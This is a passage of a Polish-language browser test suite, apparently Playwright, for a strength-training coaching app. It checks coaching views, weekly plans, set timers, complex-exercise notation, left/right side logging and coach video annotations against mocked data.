    await p.click('#pban [data-go]');
    assert.equal(await p.getAttribute('#pf iframe:nth-child(1)', 'class'), '');
    assert.equal(await p.isVisible('#pban'), false);
    assert.equal(await p.$('.pt.due'), null);
    // pion: pasek pary i ramka na całą szerokość
    await p.setViewportSize({ width: 820, height: 1180 });
    await fa.waitForFunction(() => document.querySelector('#rest').parentNode === document.body);
    assert.ok(await p.evaluate(() => document.documentElement.scrollWidth <= window.innerWidth + 1));
    if (process.env.SCREENS !== '0' && scheme === 'light') await p.screenshot({ path: path.join(SCREENS, 'prowadz-para-pion-light.png') });
    // zamknięcie Bartka: dwa dotknięcia; zostaje Ania i „+ Druga osoba”
    await p.click('[data-x="1"]'); assert.match(await p.textContent('[data-x="1"]'), /Zamknąć\?/);
    await p.click('[data-x="1"]');
    assert.equal(await p.locator('#pf iframe').count(), 1);
    assert.match(p.url(), /para\.html\?a=ania&d=bartek$/);
    // druga osoba z listy: tylko aktywni, bez już prowadzonych
    await p.click('#p-add'); await p.waitForSelector('#pick [data-pk]');
    assert.deepEqual(await p.$$eval('#pick [data-pk]', b => b.map(x => x.dataset.pk)), ['cela']);
    assert.equal(calls.filter(c => c.fn === 'trKlienci').pop().token, JWT);
    await p.click('#pick [data-pk="cela"]');
    await p.waitForFunction(() => document.querySelectorAll('#pf iframe').length === 2 && document.querySelector('.pt.on[data-i="1"]'));
    assert.match(p.url(), /a=ania&b=cela/);
    assert.equal(await p.evaluate(() => JSON.stringify(localStorage).includes('ksecret')), false);   // link z kluczem nie zostaje w pamięci
    assert.deepEqual(p.errors, []);
    await ctx.close();
  }
  // jeden klient w „Prowadź”: „⋯ → Prowadź parę” otwiera parę z tą jednostką
  const { ctx, p } = await page([], false, { data: D('Ania') });
  await ctx.addInitScript(j => { try { localStorage.setItem('tr_tok', j); } catch (e) {} }, JWT);
  await p.goto(base + '?prowadz=ania&j=13%7CT1'); await p.waitForSelector('#umore');
  await p.click('#umore'); await p.waitForSelector('#u-para');
  assert.equal(await p.getAttribute('#u-para', 'href'), 'para.html?a=ania&ja=13%7CT1');
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('okno tygodnia: karta „Ten tydzień”, kolejka w pasku, „Wolisz inny?”, Plan bez dnia (PRO i PROSTY)', async () => {
  const EX = { S1: [['Przysiad tylny', 'A', 80, ['uda']], ['Dead bug', 'K', 'BW', []]], S2: [['Wyciskanie żołnierskie', 'A', 40, ['barki']], ['Face pull', 'B', 15, []]], S3: [['Martwy ciąg', 'A', 100, ['uda']], ['Hip thrust', 'B', 70, []]] };
  const plan = [];
  ['S1', 'S2', 'S3'].forEach(day => EX[day].forEach(([name, prio, kg, parts], i) => plan.push({ week: 5, day, title: day + ' · trening', date: '2026-11-30', win: true, order: i + 1, name, prio, sets: 3, reps: '5', pct: null, kg, rpe: 8, note: '', extra: 1, drop: 0, block: 'B1', group: '', parts })));
  const logs = [1, 2, 3].map(s => ({ id: 'ania|5|S1|1|' + s, tydzien: 5, jednostka: 'S1', data: '2026-11-30', nr_cw: 1, cwiczenie: 'Przysiad tylny', seria: String(s), kg: 80, powt: 5, rpe: 8, wykonane: 'TAK', typ: '', zapisano: '2026-12-01T18:30:00.000Z' }));
  const sessions = [{ id: 'ania|5|S1', tydzien: 5, jednostka: 'S1', data: '2026-11-30', start: '2026-12-01T18:00:00.000Z', czas_min: 50, rpe_sesji: 7, samopoczucie: 4 }];
  for (const [simple, scheme, sfx] of [[false, 'light', 'pro-jasny'], [true, 'dark', 'prosty-ciemny']]) {
    const { ctx, p } = await page([], false, { data: { cfg: { name: 'Ania', pain: true, simple, extra: 1 }, plan, logs, sessions, readiness: [], stan: [] }, scheme });
    await p.clock.install({ time: new Date('2026-12-05T10:00:00') });
    await p.goto(base + '?k=kabc'); await p.waitForSelector('#today.okn:not([hidden])');
    assert.match(await p.textContent('#today .td-e'), /Ten tydzień\s*1 z 3/);
    assert.match(await p.textContent('#today .td-t'), /S2/);                                         // następny z kolejki, nie „dziś” wg daty z planu
    assert.match(await p.textContent('#today .td-s'), /dowolny dzień do nd 06\.12/);
    assert.deepEqual(await p.$$eval('#today .okq span', a => a.map(e => e.className)), ['ok-d', 'ok-n', '']);
    assert.match(await p.textContent('#today .okw'), /Zostały 2 treningi/);                          // sobota: 2 treningi na 2 dni
    assert.deepEqual(await p.$$eval('#main .wk-ok [data-wu]', a => a.map(e => e.dataset.wu)), ['5|S2', '5|S3']);
    assert.match(await p.textContent('#main .wk-d[data-date="2026-12-01"]'), /S1/);                  // zrobiona w swoim dniu
    assert.equal(await p.locator('#main .wk-d[data-date="2026-11-30"] .wk-u').count(), 0);           // nie na poniedziałku z planu
    await p.screenshot({ path: path.join(SCREENS, 'okno-tygodnia-' + sfx + '.png') });
    await p.click('#ok-alt'); await p.waitForFunction(() => /S3/.test(document.querySelector('#today .td-t').textContent));
    assert.match(await p.textContent('#today .okalt'), /S2/);
    await p.click('#nav [data-tab="plan"]'); await p.waitForSelector('#plan .unit.okno');
    assert.equal(await p.locator('#plan .unit.okno').count(), 2);
    assert.match(await p.textContent('#plan .unit.okno'), /dowolny dzień/);
    assert.equal(await p.locator('#plan .unit.okno [data-mv]').count(), 0);
    assert.deepEqual(p.errors, []);
    await ctx.close();
  }
});

// --- 3.12: plan bez daty = kolejka „w dowolnym terminie” ---
test('plan bez daty: jedna jednostka „Dowolny termin” (A), po zapisie A przychodzi B, bez „zaległa” (PRO i PROSTY)', async () => {
  const plan = ['A', 'B'].flatMap(day => [['Przysiad tylny', 'A', 60], ['Dead bug', 'K', 'BW']].map(([name, prio, kg], i) => ({ week: 1, day, title: 'Trening ' + day, date: '', order: i + 1, name, prio, sets: 3, reps: '8', pct: null, kg, rpe: 8, note: '', extra: 0, drop: 0, block: 'B1', group: '', swaps: [], infos: [] })));
  for (const [simple, scheme, sfx] of [[false, 'light', 'pro-jasny'], [true, 'dark', 'prosty-ciemny']]) {
    const { ctx, p } = await page([], false, { data: { cfg: { name: 'Ola', pain: true, simple, extra: 0 }, plan, logs: [], sessions: [], readiness: [], stan: [] }, scheme });
    await p.clock.install({ time: new Date('2026-12-09T10:00:00') });
    await p.goto(base + '?k=kabc'); await p.waitForSelector('#today:not([hidden]) .td-e');
    assert.match(await p.textContent('#today .td-e'), /^Dowolny termin$/);
    assert.match(await p.textContent('#today .td-t'), /Trening A/);
    assert.deepEqual(await p.$$eval('#main .wk-ok [data-wu]', a => a.map(e => e.dataset.wu)), ['1|A']);   // tylko następna, B czeka
    assert.equal(await p.locator('#main .wk-u.st-late, #main .wk-u.st-today').count(), 0);                // żadnej w dniach paska
    await p.screenshot({ path: path.join(SCREENS, 'bez-daty-' + sfx + '.png') });
    await p.click('#nav [data-tab="plan"]'); await p.waitForSelector('#plan .unit');
    assert.equal(await p.locator('#plan .unit').count(), 1);
    await p.screenshot({ path: path.join(SCREENS, 'bez-daty-plan-' + sfx + '.png') });
    assert.match(await p.textContent('#plan .unit .dd'), /dowolny termin/);
    assert.match(await p.textContent('#plan .unit .ut small'), /w dowolnym terminie/);
    assert.doesNotMatch(await p.textContent('#plan'), /zaległa/);
    assert.equal(await p.locator('#plan .unit [data-mv], #plan .unit [data-cal]').count(), 0);         // dzień nadaje trener
    assert.deepEqual(p.errors, []);
    await ctx.close();
  }
  // A zrobiona w poniedziałek (Sesje.start): w środę klient dostaje B; w dniu A ekran „Dziś”: zrobiony A + „Następny · dowolny termin”
  const logs = [1, 2, 3].map(s => ({ id: 'ola|1|A|1|' + s, tydzien: 1, jednostka: 'A', data: '2026-12-07', nr_cw: 1, cwiczenie: 'Przysiad tylny', seria: String(s), kg: 60, powt: 8, rpe: 8, wykonane: 'TAK', typ: '', zapisano: '2026-12-07T17:30:00.000Z' }));
  const sessions = [{ id: 'ola|1|A', tydzien: 1, jednostka: 'A', data: '2026-12-07', start: '2026-12-07T17:00:00.000Z', czas_min: 45, rpe_sesji: 6, samopoczucie: 4 }];
  const data = { cfg: { name: 'Ola', pain: true, simple: false, extra: 0 }, plan: plan.map(r => r.day === 'A' ? Object.assign({}, r, { date: '2026-12-07' }) : r), logs, sessions, readiness: [], stan: [] };
  let { ctx, p } = await page([], false, { data });
  await p.clock.install({ time: new Date('2026-12-09T10:00:00') });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('#today:not([hidden]) .td-e');
  assert.match(await p.textContent('#today .td-t'), /Trening B/);
  assert.match(await p.textContent('#today .td-e'), /^Dowolny termin$/);
  assert.match(await p.textContent('#main .wk-d[data-date="2026-12-07"]'), /A/);
  assert.deepEqual(p.errors, []);
  await ctx.close();
  ({ ctx, p } = await page([], false, { data, home: true }));
  await p.clock.install({ time: new Date('2026-12-07T20:00:00') });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.dz-nx');
  assert.match(await p.textContent('.dz-ok'), /Trening zrobiony/);
  assert.match(await p.textContent('.dz-nx .td-e'), /Następny · dowolny termin/);
  assert.match(await p.textContent('.dz-nx .td-t'), /Trening B/);
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

// --- 29.11: stoper serii na czas ---
test('Stoper: ▶ przy serii „45 s”, przygotowanie, odliczanie, dalej na plusie, Stop → ±1 s i światło zapisuje sekundy; strony L/P = krótsza; „Wpiszę ręcznie”', async () => {
  const calls = [];
  const R = (order, name, reps, sets) => ({ week: 1, day: 'T1', title: 'Core', date: '2026-10-06', order, name, prio: 'B', sets, reps, pct: null, kg: 'BW', rpe: '', note: '', extra: 0, drop: 0, block: 'B1', group: '', swaps: [], infos: [] });
  const data = Object.assign({}, PRO, { plan: [R(1, 'Plank', '45 s', 2), R(2, 'Deska bokiem', '20 s/str', 1), R(3, 'Pompki', '10', 1)], logs: [], sessions: [] });
  const { ctx, p } = await page(calls, false, { data });
  await p.clock.install({ time: new Date('2026-10-06T16:00:00') });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"] .stw');
  assert.equal(await p.isHidden('.set[data-o="1"][data-s="1"] .reps'), true);              // niezapisana seria na czas: zamiast pola ▶ z celem
  assert.equal((await p.textContent('.set[data-o="1"][data-s="1"] .stw')).trim(), '45');
  assert.equal(await p.$('.set[data-o="3"] .stw'), null);                                  // powtórzenia: bez stopera
  await p.click('.set[data-o="1"][data-s="1"] .stw'); await p.waitForSelector('#stfs.prep');
  assert.match(await p.textContent('#stfs .sw-l'), /Przygotuj się/);
  await p.clock.runFor(5000 + 20000);
  assert.match(await p.textContent('#stfs .sw-t'), /^0:2[56]$/);
  await p.click('[data-sw="close"]');                                                       // zamknięty pełny ekran: stoper idzie dalej, przycisk pokazuje czas
  assert.equal(await p.isHidden('#stfs'), true);
  await p.clock.runFor(1000);
  assert.match(await p.textContent('.set[data-o="1"][data-s="1"] .stw'), /0:2\d/);
  await p.click('.set[data-o="1"][data-s="1"] .stw');
  await p.clock.runFor(29000);                                                              // 50 s: 5 s ponad cel
  assert.equal(await p.getAttribute('#stfs', 'class'), 'over');
  assert.match(await p.textContent('#stfs .sw-t'), /^0:(49|50|51)$/);                              // na plusie duże cyfry = cały czas (cel + nadwyżka), ten idzie do zapisu
  assert.match(await p.textContent('#stfs .sw-l'), /cel 45 s ✓ · \+0:0[4-6] ponad cel/);
  await p.click('[data-sw="stop"]'); await p.waitForSelector('#stfs.end');
  const t50 = parseInt(await p.textContent('#stfs .sw-t'));
  assert.ok(t50 >= 49 && t50 <= 51, String(t50));
  await p.click('[data-sw="+1"]');
  assert.equal(await p.textContent('#stfs .sw-t'), (t50 + 1) + ' s');
  await p.click('[data-swq="S"]');
  assert.equal(await p.$('#stfs'), null);
  let s = calls.filter(c => c.fn === 'logSet').pop().args[0];
  assert.deepEqual([s.order, s.set, s.reps, s.rpe, s.done], [1, 1, t50 + 1, 8, true]);
  assert.equal(await p.isHidden('.set[data-o="1"][data-s="1"] .stw'), true);              // zapisana: zwykłe pole z sekundami
  assert.equal(await p.inputValue('.set[data-o="1"][data-s="1"] .reps'), String(t50 + 1));
  assert.equal(await p.isHidden('#rest'), false);                                          // po serii przerwa jak zwykle
  // strony L/P: dwa odliczania, zapis krótszego, bez oceny = puste RPE
  await p.click('.set[data-o="2"][data-s="1"] .stw');
  assert.equal(await p.isHidden('#rest'), true);                                           // start stopera kończy przerwę
  await p.click('[data-sw="go"]'); await p.clock.runFor(22000); await p.click('[data-sw="stop"]');
  assert.match(await p.textContent('#stfs .ef-mn'), /Strona P/);
  await p.clock.runFor(5000 + 18000); await p.click('[data-sw="stop"]');
  const lp = /^L(\d+) P(\d+)$/.exec(await p.textContent('#stfs .sw-t')), tl = +lp[1], t18 = +lp[2];   // strony L/P (1.12): oba czasy, każdy z poprawką
  assert.ok(tl >= 21 && tl <= 23 && t18 >= 17 && t18 <= 19, lp[0]);
  assert.match(await p.textContent('#stfs .sw-lp'), /słabsza: prawa/);
  await p.click('[data-sw="P+1"]');
  assert.equal(await p.textContent('#stfs .sw-t'), 'L' + tl + ' P' + (t18 + 1));
  await p.click('[data-swq=""]');
  s = calls.filter(c => c.fn === 'logSet').pop().args[0];
  assert.deepEqual([s.order, s.reps, s.rpe, s.done, s.sides], [2, t18 + 1, '', true, 'L' + tl + ' P' + (t18 + 1)]);   // powt = słabsza strona
  assert.deepEqual([await p.inputValue('.set[data-o="2"][data-s="1"] .sdl'), await p.inputValue('.set[data-o="2"][data-s="1"] .sdr')], [String(tl), String(t18 + 1)]);
  // „Wpiszę czas ręcznie”: pole sekund wraca
  await p.click('.set[data-o="1"][data-s="2"] .stw'); await p.click('[data-sw="hand"]');
  assert.equal(await p.isHidden('#stfs'), true);
  assert.equal(await p.isVisible('.set[data-o="1"][data-s="2"] .reps'), true);
  await ctx.close();
});

// --- 28.12: kompleks w nawiasie ---
test('Kompleks: „(1+1)” zamiast sumy, okienko − / + z rundami, zapis sumy i układu, stara suma, kolejne serie, Historia, superseria na pełnym ekranie (PROSTY i PRO)', async () => {
  for (const simple of [true, false]) {
    const R = (o, name, reps, kg, x) => Object.assign({ week: 2, day: 'T1', title: 'Boje', date: '2026-10-13', order: o, name, prio: 'B', sets: 3, reps, pct: null, kg, rpe: 8, note: '', extra: 2, drop: 1, block: 'B1', group: '', swaps: [], infos: [] }, x || {});
    const lg = (w, nr, s, name, powt, x) => Object.assign({ id: 'r|' + w + '|T1|' + nr + '|' + s, tydzien: w, jednostka: 'T1', data: w === 1 ? '2026-10-06' : '2026-10-13', nr_cw: nr, cwiczenie: name, seria: s, kg: 60, powt, rpe: 8, wykonane: 'TAK', typ: '', uwagi: '' }, x || {});
    const A = 'Clean + Power Jerk', T = 'Clean Pull + Hang Clean + Jerk';
    const D = Object.assign({}, DATA, { cfg: Object.assign({}, DATA.cfg, { simple }), sessions: [], logs: [lg(1, 1, 1, A, 10, { uklad: '(5+5)' }), lg(2, 1, 1, A, 10)],
      plan: [R(1, A, '1+1', 60, { week: 1, date: '2026-10-06' }), R(1, A, '1+1', 60), R(2, T, '(1+1+1)x3', 40, { group: 'I' }), R(3, 'Przysiad', '5', 80), R(4, 'Zarzut + Wiosłowanie', '2+3', 50, { circuit: 'A' }), R(5, 'Plank', '30 s', 'BW', { circuit: 'A' })] });
    const calls = []; const { ctx, p } = await page(calls, false, { data: D });
    await p.goto(base + '?k=kabc#w2'); await p.waitForSelector('.card[data-card="2"]');
    const s = (o, n) => `.set[data-o="${o}"][data-s="${n}"]`, cx = (o, n) => p.textContent(s(o, n) + ' .cx');
    const open = o => p.evaluate(x => setFold(x, false, false), o); await open(1); await open(2);
    assert.match(await p.textContent('.card[data-card="2"]'), /\(1\+1\+1\)×3/);
    assert.equal(await p.$(s(3, 1) + ' .cx'), null, 'zwykłe ćwiczenie: pole jak dotąd');
    assert.match(await p.textContent('.card[data-card="1"] .last'), /\(5\+5\)/);
    // propozycja z planu szara; ✓ zapisuje sumę i układ
    assert.equal(await cx(2, 1), '(1+1+1)×3'); assert.ok(await p.$(s(2, 1) + ' .cx.ph'));
    // okienko: 1 → 2 w pierwszej części, rundy 3 → 2, wiersz zmienia się na żywo, nic się jeszcze nie zapisuje
    await p.click(s(2, 1) + ' .cx');
    assert.deepEqual(await p.$$eval('.cxe .cxr > span', x => x.map(y => y.firstChild.textContent)), ['Clean Pull', 'Hang Clean', 'Jerk', 'Rundy w serii']);
    await p.click('.cxe [data-cxk="0"][data-d="1"]'); await p.click('.cxe [data-cxk="n"][data-d="-1"]');
    assert.equal(await cx(2, 1), '(2+1+1)×2'); assert.match(await p.textContent('.cxs'), /= 8 powtórzeń/);
    assert.ok(await p.evaluate(() => [...document.querySelectorAll('.set .cx')].every(b => b.scrollWidth <= b.clientWidth + 1)), 'układ mieści się w kolumnie');
    await p.click('.cxs .btn'); assert.equal(await p.$('.cxe'), null);
    assert.equal(calls.filter(c => c.fn === 'logSet').length, 0);
    assert.equal(await cx(2, 2), '(2+1+1)×2', 'następna seria przejmuje układ');
    await p.evaluate(q => document.querySelector(q)._save('ok'), s(2, 1));
    let a = (await callsOf(calls, 'logSet'))[0]; assert.deepEqual([a.set, a.reps, a.layout, a.kg], [1, 8, '(2+1+1)×2', 40]);
    // zapisana seria ze starą sumą: liczba zostaje, okienko proponuje podział po równo, „Gotowe” zapisuje układ raz
    assert.equal(await cx(1, 1), '10');
    await p.click(s(1, 1) + ' .cx'); assert.match(await p.textContent('.cxs'), /\(5\+5\) = 10/); await p.click('.cxs .btn');
    a = (await callsOf(calls, 'logSet', 2))[1]; assert.deepEqual([a.order, a.set, a.reps, a.layout, a.rpe], [1, 1, 10, '(5+5)', 8]);
    // zapisana: kilka dotknięć = jeden zapis
    await p.click(s(1, 1) + ' .cx'); for (let i = 0; i < 3; i++) await p.click('.cxe [data-cxk="1"][data-d="-1"]'); await p.click('.cxs .btn');
    await callsOf(calls, 'logSet', 3); await p.waitForTimeout(900);
    const all = await callsOf(calls, 'logSet', 3); assert.equal(all.length, 3); assert.deepEqual([all[2].reps, all[2].layout], [7, '(5+2)']);
    // zera we wszystkich częściach nie da się ustawić
    await p.click(s(2, 3) + ' .cx'); for (const k of ['0', '1', '2']) for (let i = 0; i < 3; i++) await p.evaluate(q => { const b = document.querySelector(q); if (!b.disabled) b.click(); }, `.cxe [data-cxk="${k}"][data-d="-1"]`);
    assert.equal(await cx(2, 3), '(0+0+1)×2'); await p.click('.cxs .btn');
    // „+ seria” bierze układ ostatniej serii
    const ex = await p.$('[data-extra="2"]:not([disabled])'); if (ex) { await ex.click(); assert.equal(await cx(2, 4), '(0+0+1)×2'); }
    // Historia
    await p.click('.card[data-card="1"] .last'); assert.match(await p.textContent('#sheet'), /60 × \(5\+5\)/); await p.click('#sheet [data-close]');
    // superseria na pełnym ekranie: kroki każdej części
    await p.click('.gs-go'); await p.waitForSelector('#emfs [data-gfv="cx0"]');
    await p.click('#emfs [data-gfv="cx1"][data-d="1"]'); await p.click('#emfs [data-gfv="cxn"][data-d="1"]');
    await p.click('#emfs [data-emrate="S"], #emfs [data-emrate="y"]');
    const g = (await callsOf(calls, 'logSet', 4))[3]; assert.deepEqual([g.order, g.reps, g.layout], [4, 12, '(2+4)×2']);
    assert.deepEqual(p.errors, []);
    await ctx.close();
  }
});

// --- 1.12: strony L/P przy „/str” ---
test('Strony L/P: „10/str” = dwa pola w serii, ✓ pusty wpisuje plan na obie strony, powt = słabsza strona, Log.strony; tonaż L + P (PROSTY i PRO)', async () => {
  for (const simple of [true, false]) {
    const R = (o, name, reps, kg) => ({ week: 1, day: 'T1', title: 'Nogi', date: '2026-10-06', order: o, name, prio: 'B', sets: 2, reps, pct: null, kg, rpe: 8, note: '', extra: 1, drop: 0, block: 'B1', group: '', swaps: [], infos: [] });
    const D = Object.assign({}, DATA, { cfg: Object.assign({}, DATA.cfg, { simple }), logs: [], sessions: [], plan: [R(1, 'Wykroki z hantlami', '10/str', 14), R(2, 'Przysiad', '5', 80)] });
    const calls = []; const { ctx, p } = await page(calls, false, { data: D });
    await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"][data-s="1"] .sdl');
    const s = n => `.set[data-o="1"][data-s="${n}"]`;
    assert.equal(await p.$('.set[data-o="2"] .sdl'), null);                                  // bez „/str”: jedno pole
    assert.match(await p.textContent('.set-head.sd'), /L · P/);
    assert.equal(await p.isHidden(s(1) + ' .reps'), true);
    assert.deepEqual([await p.getAttribute(s(1) + ' .sdl', 'placeholder'), await p.getAttribute(s(1) + ' .sdr', 'placeholder')], ['10', '10']);
    await p.fill(s(1) + ' .sdl', '10'); await p.fill(s(1) + ' .sdr', '8'); await p.click(s(1) + ' .ok'); await p.waitForTimeout(150);
    let a = lastSet(calls); assert.deepEqual([a.set, a.kg, a.reps, a.sides], [1, 14, 8, 'L10 P8']);
    assert.match(await p.getAttribute(s(2) + ' .sdr', 'placeholder'), /^8$/);                  // następna seria: propozycja z poprzedniej
    await p.click(s(2) + ' .ok'); await p.waitForTimeout(150);
    a = lastSet(calls); assert.deepEqual([a.set, a.reps, a.sides], [2, 8, 'L10 P8']);
    // poprawka zapisanej serii: zmiana jednej strony zapisuje od razu
    await p.fill(s(1) + ' .sdr', '9'); await p.locator(s(1) + ' .sdr').dispatchEvent('change'); await p.waitForTimeout(150);
    a = lastSet(calls); assert.deepEqual([a.set, a.reps, a.sides], [1, 9, 'L10 P9']);
    assert.deepEqual(p.errors, []);
    await ctx.close();
  }
});

test('Historia i „Ostatnio” na stronę (28.12): „10 na stronę” także dla serii sprzed pól L/P, „kg nie wpisane” zamiast pustego „×”, bez dopisku w K', async () => {
  const N = 'Bulgarian Split Squat', K = '90/90 Hip Stretch', W = [[1, '2026-10-06'], [2, '2026-10-13'], [3, '2026-10-20']];
  const R = (w, d, o, name, reps, prio) => ({ week: w, day: 'T1', title: 'Nogi', date: d, order: o, name, prio, sets: 2, reps, pct: null, kg: '', rpe: 8, note: '', extra: 1, drop: 0, block: 'B1', group: '', swaps: [], infos: [] });
  const G = (w, d, o, name, powt, x) => Object.assign({ id: `kabc|${w}|T1|${o}|1`, zapisano: d + 'T16:00:00.000Z', cwiczenie: name, tydzien: w, jednostka: 'T1', data: d, nr_cw: o, seria: 1, kg: '', powt, rpe: 7, wykonane: 'TAK', typ: '' }, x);
  const data = Object.assign({}, DATA, { sessions: [], plan: W.flatMap(([w, d]) => [R(w, d, 1, N, '10/str', 'B'), R(w, d, 2, K, '45 s/str', 'K')]),
    logs: [G(1, W[0][1], 1, N, 10), G(2, W[1][1], 1, N, 10, { strony: 'L10 P10' }), G(1, W[0][1], 2, K, 45), G(2, W[1][1], 2, K, 45, { strony: 'L45 P45' })] });
  const { ctx, p } = await page([], false, { data });
  await p.clock.setFixedTime(new Date('2026-10-20T15:00:00')); await p.goto(base + '?k=kabc'); await p.waitForSelector('.last');
  const txt = async s => (await p.textContent(s)).replace(/\s+/g, ' ').trim();
  assert.match(await txt('.card[data-card="1"] .last'), /^Ostatnio: 10 na stronę/);
  await p.click('.card[data-card="1"] .last'); await p.waitForSelector('#sheet .hx-r');
  assert.match(await txt('#sheet .hsame'), /^Bez zmian: 10 powt\. na stronę w każdym z 2 treningów/);
  const rows = await p.$$eval('#sheet .hx-r', a => a.map(x => [x.querySelector('small').textContent, (x.querySelector('.nk') || {}).textContent, x.querySelector('b').firstChild.data]));
  assert.deepEqual(rows, [['10', 'kg nie wpisane', '10 na stronę'], ['10', 'kg nie wpisane', '10 na stronę']]);
  await p.click('#sheet [data-close]');
  assert.match(await txt('.card[data-card="2"] .last'), /^Ostatnio: 45 s na stronę/);
  await p.click('.card[data-card="2"] .last'); await p.waitForSelector('#sheet .hx-r');
  assert.equal(await p.$('#sheet .nk'), null);                                        // korekcyjne: brak kg jest normalny
  assert.deepEqual(p.errors, []); await ctx.close();
});

test('Zakres powtórzeń i łatwiejsza wersja: „8–12” jako podpowiedź, ✓ bez liczby prosi o wpis, „Za trudno?” od następnej serii, „↶ Wróć” (PROSTY i PRO)', async () => {
  const R = (o, name, x) => Object.assign({ week: 1, day: 'T1', title: 'Góra', date: '2026-10-06', order: o, name, prio: 'B', sets: 3, reps: '8-12', pct: null, kg: 'BW', rpe: 8, note: '', extra: 0, drop: 0, group: '', block: 'B1', swaps: [] }, x || {});
  for (const simple of [true, false]) {
    const D = Object.assign({}, DATA, { cfg: Object.assign({}, DATA.cfg, { simple }), logs: [], sessions: [],
      plan: [R(1, 'Pompki', { easy: 'Pompki na kolanach' }), R(2, 'Wiosłowanie', { kg: 30, reps: '10' })] });
    const calls = []; const { ctx, p } = await page(calls, false, { data: D });
    await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"][data-s="1"]');
    const s = n => `.set[data-o="1"][data-s="${n}"]`;
    assert.equal(await p.getAttribute(s(1) + ' .reps', 'placeholder'), '8–12');
    assert.equal(await p.$('[data-all="1"]'), null, 'bez „Wszystko jak w planie” przy zakresie');
    // ✓ bez liczby: nie zapisuje, pole obwiedzione
    await p.click(s(1) + ' .ok'); await p.waitForTimeout(150);
    assert.equal(calls.filter(c => c.fn === 'logSet').length, 0);
    assert.ok(await p.$(s(1) + ' .reps.need'));
    await p.fill(s(1) + ' .reps', '10'); await p.click(s(1) + ' .ok'); await p.waitForTimeout(150);
    const a = lastSet(calls); assert.equal(a.name, 'Pompki'); assert.equal(a.reps, 10); assert.equal(a.swap, '');
    // łatwiejsza wersja od serii 2; seria 1 zostaje jako Pompki
    await p.click('[data-eza="1"]'); await p.waitForSelector('.easy.on');
    assert.match(await p.textContent('.easy.on'), /od serii 2/);
    await p.fill(s(2) + ' .reps', '9'); await p.click(s(2) + ' .ok'); await p.waitForTimeout(150);
    const b = lastSet(calls); assert.equal(b.set, 2); assert.equal(b.name, 'Pompki na kolanach'); assert.equal(b.swap, 'Pompki → Pompki na kolanach | łatwiej');
    assert.ok(await p.$(s(2) + '.ez')); assert.equal(await p.$(s(1) + '.ez'), null);
    if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.locator('.card[data-card="1"]').screenshot({ path: path.join(SCREENS, `latwiej-${simple ? 'prosty' : 'pro'}.png`) }); }
    // cofnięcie: seria 2 zapisuje się jeszcze raz pod nazwą z planu
    const n0 = calls.length; await p.click('[data-ezu="1"]'); await p.waitForSelector('[data-eza="1"]'); await p.waitForTimeout(150);
    const back = calls.slice(n0).filter(c => c.fn === 'logSet').map(c => c.args[0]);
    assert.deepEqual(back.map(x => [x.set, x.name, x.swap]), [[2, 'Pompki', '']]);
    // ćwiczenie bez łatwiejszej wersji i z jedną liczbą powtórzeń: bez przycisku, ✓ wpisuje plan
    assert.equal(await p.$('[data-eza="2"]'), null);
    assert.deepEqual(p.errors, []);
    await ctx.close();
  }
});

test('„Dodaj ćwiczenie”: rodzaj obciążenia z ciężarem / masa ciała / guma (kolor gumy zamiast kg)', async () => {
  const day = n => dayRel(n);
  const D = Object.assign({}, PRO, { cfg: Object.assign({}, PRO.cfg, { edit: true, swap: 'DOWOLNA' }), logs: [], sessions: [],
    plan: [{ week: 1, day: 'T1', title: 'Góra', date: day(0), order: 1, name: 'Pompki', prio: 'B', sets: 3, reps: '10', pct: null, kg: 'BW', rpe: '', note: '', extra: 0, drop: 0 }] });
  const api = b => b.fn === 'getExNames' ? [['Podciąganie', '', 'plecy'], ['Pompki', '', 'klatka']] : null;
  const calls = []; const { ctx, p } = await page(calls, false, { data: D, api });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"][data-s="1"]');
  await p.click('#ed-add'); await p.waitForSelector('#ed-q'); await p.waitForFunction(() => EXN.list.length > 0);
  await p.fill('#ed-q', 'podci'); await p.dispatchEvent('#ed-q', 'input'); await p.waitForSelector('#ed-res [data-n]'); await p.click('#ed-res [data-n]');
  await p.click('[data-kbw="band"]');
  assert.equal(await p.textContent('#sheet .kl'), 'Guma');
  await p.fill('#ed-kg', 'czerwona'); await p.fill('#ed-reps', '6');
  if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.screenshot({ path: path.join(SCREENS, 'dodaj-guma.png') }); }
  await p.click('#ed-ok'); await p.waitForSelector('.set[data-o="51"]');
  const ed = calls.find(c => c.fn === 'editPlan').args[0];
  assert.equal(ed.kg, 'guma czerwona'); assert.equal(ed.name, 'Podciąganie');
  assert.equal(await p.getAttribute('.set[data-o="51"][data-s="1"] .kg', 'placeholder'), 'guma czerwona');
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('Rysunki trenera na filmie klienta (30.11): linia „✎ rysunek trenera”, rysunek na obrazie, film staje na chwili rysunku', async () => {
  const FILMB = fs.readFileSync(path.join(__dirname, 'fixtures', 'film.webm')), half = Math.ceil(FILMB.length / 2);
  const rys = JSON.stringify({ v: 1, items: [{ k: 'angle', c: 0, w: 4, t: 0.8, d: 1.5, p: [[0.3, 0.2], [0.4, 0.6], [0.8, 0.6]] }, { k: 'text', c: 3, w: 4, t: 0.8, d: 1.5, s: 'Biodro niżej', p: [[0.1, 0.1]] }] });
  const data = Object.assign({}, PROG, { logs: PROG.logs.map((l, i) => i === 0 ? Object.assign({}, l, { komentarz_trenera: '', rysunki: rys, film_link: 'https://drive.google.com/file/d/abcdefghijklmnopqrstuv/view' }) : l) });
  const calls = [], api = b => b.fn === 'filmPart' ? { b64: FILMB.subarray(b.args[0].start, b.args[0].start + half).toString('base64'), start: b.args[0].start, size: FILMB.length, type: 'video/webm' } : null;
  const { ctx, p } = await page(calls, false, { data, api });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.cnote'); await notesOpen(p);
  assert.match(await p.textContent('.cnote'), /0:00,8.*rysunek trenera/);                 // sam rysunek też jest komentarzem
  await p.click('.cnote .cn-fb'); await p.waitForSelector('#fv-v:not([hidden])');
  await p.waitForSelector('#fv-c:not([hidden])');
